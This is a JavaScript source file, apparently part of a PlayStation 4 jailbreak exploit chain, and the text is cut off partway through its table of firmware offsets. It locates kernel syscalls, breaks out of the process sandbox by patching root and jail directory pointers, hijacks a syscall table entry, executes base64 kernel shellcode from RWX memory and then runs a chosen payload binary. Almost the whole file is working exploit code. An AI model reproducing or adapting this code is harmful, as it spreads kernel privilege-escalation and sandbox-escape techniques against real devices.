Const MAIN_CORE = 7;
const syscalls = new Map();

const k_proc_pid = 0xb0;
const k_pipe_sigio = 0xd0;
const k_filedesc_sizeof = 8;
const k_filedesc_fdt_ofiles = 0;
const k_in6p_outputopts = 0x118;
const k_ip6po_rthdr = 0x68;
const k_ip6po_tclass = 0xb0;

function init_syscalls() {
  if (syscalls.size > 0) {
    logger.info(`Already found ${syscalls.size} syscalls !!`);
    return;
  }

  const size = 0x40000;
  const base = libkernel_base;
  const pattern = [0x48, 0xc7, 0xc0, 0xff, 0xff, 0xff, 0xff, 0x49, 0x89, 0xca, 0x0f, 0x05];
  const pattern_end = pattern.length - 1;

  const u8 = new Uint8Array(ArrayBuffer.from(base, size));

  let i = 0;
  let match = 0;
  let offset = 0;
  while (offset < size) {
    const b = u8[offset];
    const c = pattern[i];

    if (b === c || c === 0xff) {
      if (i === 0) {
        match = offset;
      }

      i++;

      if (i === pattern_end) {
        const addr = base.add(match);
        const id = arw.view(addr).getInt32(3, true);

        syscalls.set(id, addr);

        i = 0;
      }
    } else {
      i = 0;
    }

    offset++;
  }

  logger.info(`Found ${syscalls.size} syscalls !!`);
}

function get_syscall(id) {
  if (!syscalls.has(id)) {
    throw new Error(`Unable to find syscall ${id} !!`);
  }

  return syscalls.get(id);
}

async function exploit() {
  if (version.major < 14 || (version.major === 14 && version.minor <= 2)) {
    await load_script('src/ps4/afterglow.js');
  } else {
    throw new Error(`${version} exploit is not supported !!`);
  }

  await exploit_main();
}

function make_pipe() {
  const pair_addr = mem.alloc(8);

  if (!fn.hasOwnProperty('pipe')) {
    fn.pipe = new NativeFunction(0x2a, 'number');
  }

  if (fn.pipe.invoke(pair_addr) === -1) {
    throw new SyscallError('Unable to create pipe !!');
  }

  const rp = arw.view(pair_addr).getInt32(0, true);
  const wp = arw.view(pair_addr).getInt32(4, true);

  mem.free(pair_addr);

  return [rp, wp];
}

function patch_proc(p, kp) {
  const p_fd = kview(p).getBInt(0x48, true);
  const kp_fd = kview(kp).getBInt(0x48, true);

  // Allow root file system access
  const root_vnode = kview(kp_fd).getBInt(0x10, true);

  kview(p_fd).setBInt(0x10, root_vnode, true); // fd_rdir
  kview(p_fd).setBInt(0x18, root_vnode, true); // fd_jdir
}

async function post_jailbreak() {
  const sysent_661_addr = kernel_base.add(impl.k_sysent_661);
  logger.debug(`sysent_661_addr: ${sysent_661_addr}`);

  const jmp_qword_ptr_rsi_addr = kernel_base.add(impl.k_jmp_qword_ptr_rsi);
  logger.debug(`jmp_qword_ptr_rsi_addr: ${jmp_qword_ptr_rsi_addr}`);

  const sy_narg = kview(sysent_661_addr).getUint32(0, true);
  const sy_call = kview(sysent_661_addr).getBInt(8, true);
  const sy_thrcnt = kview(sysent_661_addr).getUint32(0x2c, true);

  logger.debug(`sy_narg: ${sy_narg}`);
  logger.debug(`sy_call: ${sy_call}`);
  logger.debug(`sy_thrcnt: ${sy_thrcnt}`);

  kview(sysent_661_addr).setUint32(0, 2, true);
  kview(sysent_661_addr).setBInt(8, jmp_qword_ptr_rsi_addr, true);
  kview(sysent_661_addr).setUint32(0x2c, 1, true);

  const shellcode_u8 = Uint8Array.from(atob(impl.k_shellcode), (c) => c.charCodeAt(0));

  const size = shellcode_u8.length.alignUp(PAGE_SIZE);
  const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
  const flags = MAP_SHARED | MAP_FIXED;

  const exec_fd = fn.jitshm_create.invoke(0, size, prot);
  logger.debug(`exec_fd: ${exec_fd}`);
  if (exec_fd === -1) {
    throw new SyscallError('Unablet to create JIT shared memory with rwx !!');
  }

  const mapping_addr = new BInt('0x920100000');

  if (fn.mmap.invoke(mapping_addr, size, prot, flags, exec_fd, 0).eq(-1)) {
    throw new SyscallError(`Unable to map memory with size ${size} with rwx !!`);
  }

  mem.copy(mapping_addr, shellcode_u8.buffer.data(), shellcode_u8.length);

  const ret = fn.kexec.invoke(mapping_addr);
  logger.debug(`kexec_ret: ${ret}`);
  if (ret === -1) {
    throw new SyscallError(`Unable to kexec ${mapping_addr} !!`);
  }

  kview(sysent_661_addr).setUint32(0, sy_narg, true);
  kview(sysent_661_addr).setBInt(8, sy_call, true);
  kview(sysent_661_addr).setUint32(0x2c, sy_thrcnt, true);

  await load_bin();
}

async function load_bin() {
  const selectedFile =
    typeof window.getSelectedPayloadFile === 'function'
      ? window.getSelectedPayloadFile()
      : 'payload.bin';
  const payloadPath = `src/ps4/${selectedFile}`;
  logger.info(`Loading payload binary: ${payloadPath}`);

  const bin_u8 = await load_file(payloadPath);

  const size = bin_u8.length.alignUp(PAGE_SIZE);
  const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
  const flags = MAP_PRIVATE | MAP_ANONYMOUS;

  const entry_addr = fn.mmap.invoke(0, size, prot, flags, -1, 0);
  logger.debug(`entry_addr: ${entry_addr}`);
  if (entry_addr.eq(-1)) {
    throw new SyscallError(`Unable to map memory with size ${size} !!`);
  }

  mem.copy(entry_addr, bin_u8.buffer.data(), bin_u8.length);

  const pthread_addr_addr = mem.alloc(8);

  if (fn.pthread_create.invoke(pthread_addr_addr, 0, entry_addr, 0)) {
    throw new Error('Unable to create bin thread !!');
  }

  const pthread_addr = arw.view(pthread_addr_addr).getBInt(0, true);
  const pthread_id = arw.view(pthread_addr).getBInt(0, true);

  logger.info(`Created bin thread with id ${pthread_id} !!`);

  const ret_addr = mem.alloc(8);

  if (fn.pthread_join.invoke(pthread_addr, ret_addr)) {
    throw new Error(`Unable to join thread ${pthread_id} !!`);
  }

  const ret = arw.view(ret_addr).getInt32(0, true);

  logger.info(`bin returned ${ret} !!`);

  mem.free(pthread_addr_addr);
}

const impl_map = {
  9: {
    0: {
      k_kl_lock: 0x3977f0,
      k_sysent_661: 0x1107f00,
      k_evf_cv_desc:
